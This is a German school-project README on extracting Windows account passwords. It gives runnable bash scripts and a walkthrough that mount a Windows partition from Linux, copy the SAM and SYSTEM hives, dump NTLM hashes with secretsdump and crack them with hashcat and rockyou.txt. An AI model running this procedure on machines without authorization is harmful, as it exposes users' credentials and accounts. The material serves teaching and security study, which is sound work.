# 1. _Serverpasswörter_auslesen

> [!IMPORTANT]
> Dies ist nur ein Schulprojekt, und enthält keine wichtigen / secret Daten. Doch! veröffentliche niemals deine Hashes geschweige denn SAM und SYSTEM in einem seriösen Projekt!

## 1.1. TOC
<!-- TOC -->
- [1. \_Serverpasswörter\_auslesen](#1-_serverpasswörter_auslesen)
  - [1.1. TOC](#11-toc)
  - [1.2. Quickstart](#12-quickstart)
    - [1.2.1. Arch based Gnu/Linux Distros](#121-arch-based-gnulinux-distros)
    - [1.2.2. Debian based Gnu/Linux Distros](#122-debian-based-gnulinux-distros)
  - [1.3. Befehle im Detail](#13-befehle-im-detail)
    - [1.3.1. System Updaten](#131-system-updaten)
    - [1.3.2. Alle Abhängigkeiten herunterladen](#132-alle-abhängigkeiten-herunterladen)
      - [1.3.2.1. Herunterladen](#1321-herunterladen)
    - [1.3.3. Richtigen Way um Windows Server zu mounten](#133-richtigen-way-um-windows-server-zu-mounten)
      - [1.3.3.1. Die richtige Partition finden](#1331-die-richtige-partition-finden)
      - [1.3.3.2. Partition mounten](#1332-partition-mounten)
      - [1.3.3.3. Wenn nicht zugegriffen werden kann auf das mount](#1333-wenn-nicht-zugegriffen-werden-kann-auf-das-mount)
    - [1.3.4. Sicherheitscopies erstellen und extra Datein erstellen](#134-sicherheitscopies-erstellen-und-extra-datein-erstellen)
    - [1.3.5. Grep](#135-grep)
    - [1.3.6. Das Main Feature -  Decrypten](#136-das-main-feature----decrypten)
      - [1.3.6.1. Secretsdump](#1361-secretsdump)
      - [1.3.6.2. Hashcat](#1362-hashcat)
  - [1.4. Praktisches Ausführen](#14-praktisches-ausführen)
    - [1.4.1. Definitionen](#141-definitionen)
    - [1.4.2. Erstmal den richtige Partition fürs Mounting finden](#142-erstmal-den-richtige-partition-fürs-mounting-finden)
    - [1.4.3. Mounten](#143-mounten)
    - [1.4.4. Alles rund um die SAM](#144-alles-rund-um-die-sam)
    - [1.4.5. File kopieren um diese **NICHT** zu zerstören](#145-file-kopieren-um-diese-nicht-zu-zerstören)
    - [1.4.6. Nun mit Secretsdump](#146-nun-mit-secretsdump)
    - [1.4.7. Datei bereinigen](#147-datei-bereinigen)
    - [1.4.8. Daten decrypten](#148-daten-decrypten)
  - [1.5. Sonstiges](#15-sonstiges)
    - [1.5.1. Versionen](#151-versionen)
    - [1.5.2. Für weitere Hilfe](#152-für-weitere-hilfe)
      - [1.5.2.1. Die besagten MAN Pages](#1521-die-besagten-man-pages)

## 1.2. Quickstart
Hier ein Quickstart Script (es sind einfach alle Befehle von [Befehle im Detail](#13-befehle-im-detail))

### 1.2.1. Arch based Gnu/Linux Distros

```bash
#!/bin/bash
# Gnu/Linux Arch Linux
# dep: pacman, yay
SAM="/mnt/Windows/System32/config/SAM"
SYS="/mnt/Windows/System32/config/SYSTEM"

    # Full System Update
    sudo pacman -Syu --noconfirm

    # hashcat + wordlists
    sudo pacman -S hashcat wordlists --noconfirm

    # secretsdump is smarter than samdump!
    sudo pacman -S python-pip impacket

    # let the user choose
    lsblk -f

    # if ntfs3 wont work (ntfsfix)
    sudo pacman -S ntfs-3g

    mkdir -p /mnt
    read -p "Parition (type in the partition name (fe: sda2)): "part
    [[ -b "/dev/$part" ]] || { echo "Not found!"; exit 1; }

    # fix the mount
    sudo mount -t ntfs3 -o force "/dev/$part" /mnt && echo "Mounted on /mnt"
    sudo ntfsfix "/dev/$part"

    cp "$SAM" ~/Desktop/SAM.copy

    touch ~/Desktop/SAM.cracked
    touch ~/Desktop/SAM.cleaned

    secretsdump.py -sam $SAM -system $SYS LOCAL > ~/Desktop/SAM.cracked
    grep -v '^\[' ~/Desktop/SAM.cracked > ~/Desktop/SAM.cleaned
    hashcat -m 1000 ~/Desktop/SAM.cleaned /usr/share/wordlists/rockyou.txt
    cat ~/Desktop/SAM.cleaned
```

### 1.2.2. Debian based Gnu/Linux Distros

> [!NOTE]
> Es könnte sein das dieses Debian Script nicht zu 100% funktioniert,
> da nur das Gnu/Linux Arch Linux getestet wurde.

```bash
#!/bin/bash
# Gnu/Linux Debian
# dep: apt
SAM="/mnt/Windows/System32/config/SAM"
SYS="/mnt/Windows/System32/config/SYSTEM"

    # Full System Update
    sudo apt update && sudo apt upgrade -y

    # hashcat + wordlists
    sudo apt install -y hashcat wordlists

    # secretsdump
    pip install impacket --break-system-packages

    # let the user choose
    lsblk -f

    # ntfs-3g
    sudo apt install -y ntfs-3g

    mkdir -p /mnt
    read -p "Partition (type in the partition name (fe: sda2)): " part
    [[ -b "/dev/$part" ]] || { echo "Not found!"; exit 1; }

    # fix + mount
    sudo mount -t ntfs-3g -o force "/dev/$part" /mnt && echo "Mounted on /mnt"
    sudo ntfsfix "/dev/$part"

    cp "$SAM" ~/Desktop/SAM.copy

    touch ~/Desktop/SAM.cracked
    touch ~/Desktop/SAM.cleaned

    secretsdump.py -sam "$SAM" -system "$SYS" LOCAL > ~/Desktop/SAM.cracked
    grep -v '^\[' ~/Desktop/SAM.cracked > ~/Desktop/SAM.cleaned
    hashcat -m 1000 ~/Desktop/SAM.cleaned /usr/share/wordlists/rockyou.txt
    cat ~/Desktop/SAM.cleaned
```

## 1.3. Befehle im Detail
(Hierbei wird nur Gnu/Linux Arch Linux im Detail Schritt für Schritt durchgegangen)

### 1.3.1. System Updaten
Zuerst müssen alle Systeme geupdated werden.

Dafür muss mit mit folgenden Befehlen das System grundlegend upgedated werden (ist immer hilfreich, da manchmal mirror lists veraltet sein können).

```bash
sudo apt update && sudo apt upgrade
```

### 1.3.2. Alle Abhängigkeiten herunterladen
Dann müssen alle abhängigkeiten für das behabte Vorhaben heruntergeladen werden.

Folgende Abhängigkeiten:
1. hashcat
2. worldlists
3. (optional:) ntfsfix (in:) pip install impacket --break-system-packages

#### 1.3.2.1. Herunterladen
(Wie gesagt wird hier nur Gnu/Linux Debian behandelt in der Anleitung:)

```bash
sudo apt install -y hashcat wordlists
pip install impacket --break-system-packages
```

### 1.3.3. Richtigen Way um Windows Server zu mounten

#### 1.3.3.1. Die richtige Partition finden

Mit folgendem Befehl können alle Partitions angezeigt werden:

```bash
lsblk -f
```

Dieser Befehl zeigt alle Potentiell möglichen Partitions die ins System eigefügt sind / können (mounten)

#### 1.3.3.2. Partition mounten

Wenn man die richtige Partition gefunden hat, kann nun diese gemountet ("ins System eingeführt werden" / "aktiviert werden")

```bash
sudo mount -t ntfs-3g -o force "/dev/$part" /mnt
```

> [!IMPORTANT]
> "$PART" muss mit dem Partitionname ersetzt werden!

#### 1.3.3.3. Wenn nicht zugegriffen werden kann auf das mount

> Es kann auf das Partition zugegriffen werden, wenn (angenommen es wurde auf /mnt gemountet) dann kann darauf per (zB: cd /mnt zugegriffen werden)

```bash
sudo ntfsfix "/dev/$part"
```

Wobei hier wieder "$PART" mit dem Partitionnamen ersetzt werden muss.


### 1.3.4. Sicherheitscopies erstellen und extra Datein erstellen

Mit `touch` kann ein leeres Folder erstellt werden.

```bash
touch ~/Desktop/SAM.cracked
touch ~/Desktop/SAM.cleaned
```

Mit `cp` kann eine Copy von einer Datei erstellt werden.

```bash
cp "$SAM" ~/Desktop/SAM.copy
```

> ("$SAM" mit dem echten SAM Pfad zur Datei ersetzen)

Namensgebung könnte hier etwas verbose und komisch wirken. Aber nach eigenen wünschen kann dies auch angepasst werden.

- Kopie der echten SAM irgentwo anlegen wo es wieder gefunden werden kann. Am besten kein relativer Pfad - sondern ein absoluter Pfad.
- Zuerst die binary daten in cracked
- Dann die Daten von cracked alles unwichtige löschen und die Hashes zu lesbare Daten umwandeln / cracken.

### 1.3.5. Grep
`Grep` ist ein GNU (Gnu's not Unix) Cli (Command Line interface) Tool (Ein digitales zu unterstützendes Werkzeug).

[Man Page](https://man7.org/linux/man-pages/man1/grep.1p.html)

### 1.3.6. Das Main Feature -  Decrypten
Nun die wichtigsten Func um diese Aufgabe zu lösen.

#### 1.3.6.1. Secretsdump
`Secretdump` ist ein CLI tool, welches dieses spezielle SAM (binary) in hashes umwandeln kann. Damit dann auch `Hashcat` diese Hashes brute force try and errorn kann, muss das SYS FILE auch mitverwendet werden (bei Hashcat und Secretdump) um eben diese Refs zu finden. Und die Lösung klar anzeigen zu können.

```bash
secretsdump.py -sam "$SAM" -system "$SYS" LOCAL > ~/Desktop/SAM.cracked
# cli cmd          same path         sys pfad             neue datei bei:
```

#### 1.3.6.2. Hashcat
Um von den Hashes mit den Table nun auch menschlich lesbare Ergebnisse zu erkennen muss noch ein Cracking tool, wie etwa `Hashcat` verwendet werden.

```bash
hashcat -m 1000 ~/Desktop/SAM.cleaned /usr/share/wordlists/rockyou.txt
# cli cmd   archit       file path                table
```

## 1.4. Praktisches Ausführen
Hier sind meine Arbeiten, wie praktisch arbeite

### 1.4.1. Definitionen

> [!IMPORTANT]
> Als allererstens: Ich werde hierbei keine manuellen GUIs verwenden, dies bedeutet auch kein Dolphine etc... ("Explorer" like)
> Sondern werde diese einfach per cli richtig mounten und dann zugreifen

> Zudem werden hier keine Dependencies mehr erklärt. Für diese Informationen lese bitte den Quickstart, wie es in Gnu/Linux Debian oder Arch Linux geht.

### 1.4.2. Erstmal den richtige Partition fürs Mounting finden

![alt text](image-5.png)

Hierbei kann gesehen werden, dass die sda3 47G max zur Verfügung hat, was auch größer ist als alles anders. Da ich weiß das mein Arch unter 20G hat kann ich davon ausgehen das es Windows ist!

Zudem ist ntfs meist ein Windows Table.

### 1.4.3. Mounten

![alt text](image-6.png)

Hierbei wurde schon beim vorherigen Versuch die Dir /mnt/win erstellt!

(`mkdir /mnt/win`) / alle einzelnd erstellen!

> Nun kann darauf Zugegriffen werden.

### 1.4.4. Alles rund um die SAM

Um nun auf die SAM file zugreifen zu können muss einfach in folgenden dir bewegt werden: **/mnt/win/Windows/System32/config/SAM**

Ausgegeben kann diese mit `cat` werden.

kleiner Cat ausschnitt:
![alt text](image-7.png)

Man kann sehen das dieses File encrypted ist, und um es zu Decrypten muss nun mit folgender Reihenfolge folgendes angewand werden (ein bsp):

secretsdump -> hasmap -> komplett entschlüsselt!

### 1.4.5. File kopieren um diese **NICHT** zu zerstören

> [!IMPORTANT]
> Um Files nicht zu zerstören oder zu beschädigen empfiehlt sich eigenltich immer eine Copy von dem Original zu nutzen / weiterzunutzen!

![alt text](image-9.png)

Als Info: ich habe die Datei (das Copy) SAM.copy genannt

### 1.4.6. Nun mit Secretsdump

Damit es keine bin Daten mehr sind sondern "lesbare" Hashes muss es nun zB mit `secretsdump` 

> [!NOTE]
> Möglicherweise muss der Package manager seine Mirror List etc geupdatet werden. Siehe Quickstart wie man seinen Package Manager updatet! / System selbst Updaten

Aber zuvor noch die Datei erstellen damit secretsdump auch die hashes irgentwo ablegen kann:
![alt text](image-10.png)

![alt text](image-11.png)

> [!NOTE]
> Wobei es auch noch sinnvoll gewesen wäre, wenn das System File auch noch eine Sicherheitskopie bekommen hätte...

Dies ist nun das File:
![alt text](image-12.png)

> [!IMPORTANT]
> Dies ist nur ein Schulprojekt, und enthält keine wichtigen / secret Daten. Doch! veröffentliche niemals deine Hashes geschweige denn SAM und SYSTEM in einem seriösen Projekt!

### 1.4.7. Datei bereinigen

Da secretsdump nicht nur die hashes im stream ausgegeben hat sondern auch overhead ("debug"), muss dieser nun entfernt werden.

Ich habe mich hierfür für den nicht manuellen weg entschieden.

![alt text](image-13.png)

1. per grep alles andere als '[' löschen (Alle Zeilen weg die mit '[' anfangen)

    Damit das grep versteht muss backslash + '[' übergeben werden damit grep versteht das es sich um eine eckige Klammer handelt, die sich öffnet.

2. Hier wird nur noch alles ausgegeben und gezeigt das auch wirklich das FILE `SAM.cleaned.cleaned` erzeugt wurde.

3. noch manuell die erste Zeile gelöscht, per `nano` in das FILE und dann einfach die erste Zeile weg
"Impacket ..."

### 1.4.8. Daten decrypten
Zum decrypten habe ich hier hashcat genutzt. (ist übrigens für Gnu/Linux Arch Linux in **AUR**)

![alt text](image-17.png)

> [!NOTE]
> Dies würde aber 4.6 * 10^29 Kombis geben und würde 146 Milliarden Jahre dauern. Nicht wirklich zu empfählen. (Even mit ~100 GB/s GPU)

> [!IMPORTANT]
> Man könnte sich das leben leichter machen und eine sogenannte `wordlists` verwenden. Aber diese erhalten halt auch nur die am meist genutzten Passwörter!

## 1.5. Sonstiges

Hier werden für die Anleitung noch zusätzliche Informationen angezeigt.

### 1.5.1. Versionen

Grep version:
![grep version png](image.png)

Hashcat version:
![hashcat version png](image-1.png)

Secretsdump version:
![secretsdump version png](image-15.png)

Bash version:
![bash version png](image-4.png)

Cat version: (und alle weiteren GNU Coreutils)
![cat version png](image-8.png)

Yay version:
![yay version png](image-14.png)

### 1.5.2. Für weitere Hilfe

[Arch WIKI](https://wiki.archlinux.org/title/Main_page)

> [!IMPORTANT]
> Dies ist zwar ein Wiki meist genutzt für das Distro Gnu/Linux Arch Linux, jedoch ist dies auch das genaueste und am meist maintente Wiki für die ganzen Distros.

- Man Pages

> Diese geben für jeden möglichen bash cmd eine sehr ausführliche Beschreibung. Zudem gibt es nicht nur bash (...)

#### 1.5.2.1. Die besagten MAN Pages

Es gibt von "jedem" eine Man list, doch für die beste und neueste Ergebnisse einfach: 
`man ERSETZEMICH` 
ersetze es mit das was du wissen willst... zB mit `cat`